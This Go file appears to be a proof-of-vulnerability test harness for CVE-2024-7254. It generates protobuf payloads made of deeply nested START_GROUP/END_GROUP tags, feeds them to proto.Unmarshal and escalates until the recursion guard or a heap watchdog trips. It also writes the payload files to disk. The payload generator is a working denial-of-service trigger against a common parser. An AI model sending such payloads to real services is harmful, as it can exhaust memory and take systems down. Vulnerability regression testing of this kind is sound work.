// Command protobuf-01-nested-groups — `200n` nested `START_GROUP` tags followed by their `END_GROUP` tags — the CVE-2024-7254 shape.
//
// Runs the shared go-ttt escalation harness: generate g(n), consume it, and print one line per level
// until the consumer dies or the watchdog fires. Every string the harness prints is fixed by the
// protocol run-all-povs-go.sh greps and build-analysis-summary.py regresses over.
//
//	go run .                  # escalate (what run-all-povs-go.sh does)
//	go run . -emit ../input   # regenerate the committed payloads
package main

import (
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"time"

	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/emptypb"

	"github.com/ssc-fort/go-ttt/escalate"
)

var (
	capGB      = flag.Float64("cap", 4, "abort the run if live heap exceeds this many GB (0 = no watchdog)")
	escalateOn = flag.Bool("escalate", false, "accepted for runner parity; escalation is the default mode")
	emitDir    = flag.String("emit", "", "write g(1..10) to this directory instead of escalating")
)

func main() {
	flag.Parse()
	_ = *escalateOn
	if *emitDir != "" {
		if err := emit(*emitDir); err != nil {
			fmt.Fprintln(os.Stderr, "emit:", err)
			os.Exit(1)
		}
		return
	}
	// Go has no hard heap cap (GOMEMLIMIT is a GC target), so the PoV's own watchdog is the only
	// bound. run-all-povs-go.sh reports a watchdog abort as out-of-memory.
	if *capGB > 0 {
		go heapWatchdog(*capGB, escalate.Abort)
	}
	escalate.Run(escalate.Spec{Generate: generate, Consume: consume})
}

// generate builds g(level): n nested START_GROUP tags then the matching END_GROUP tags.
//
// NB: this previously stepped 200 groups per level, which steps over the bound rather than finding
// it — protowire's default recursion limit is 10000, so the instance jumped from 9800 to 10000 to
// 10200 and could not report where the guard fires. (The pypi sibling has the same step against a
// limit of 100, so its smallest payload is already double the bound.) One group per level locates
// it exactly: 10001 parses, 10002 does not. Fixed 2026-10-07.
func generate(level int) ([]byte, error) {
	n := max(1, level)
	b := make([]byte, 0, n*2)
	for i := 0; i < n; i++ {
		b = append(b, 0x0b)
	}
	for i := 0; i < n; i++ {
		b = append(b, 0x0c)
	}
	return b, nil
}

// consume runs the trigger: proto.Unmarshal walks the wire format, recursing to skip unknown groups
func consume(data []byte) error {
	// Empty has no fields, so every group/field below is unknown — which still has to be walked
	// and skipped, and skipping a group is what recurses.
	return proto.Unmarshal(data, &emptypb.Empty{})
}

// emit writes g(1..10) into dir, which is how input/ was produced.
func emit(dir string) error {
	for n := 1; n <= 10; n++ {
		b, err := generate(n)
		if err != nil {
			return err
		}
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("nested-groups-%d.pb", n)), b, 0o644); err != nil {
			return err
		}
	}
	return nil
}

// heapWatchdog reports through report once live heap crosses limitGB. What the parser accumulates
// stays reachable, so the GC reclaims none of it and crossing the cap is terminal.
func heapWatchdog(limitGB float64, report func(string)) {
	limit := uint64(limitGB * (1 << 30))
	for {
		var m runtime.MemStats
		runtime.ReadMemStats(&m)
		if m.HeapAlloc > limit {
			report(fmt.Sprintf("watchdog: live heap passed %.1f GB and is still growing -> would OOM", limitGB))
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
}
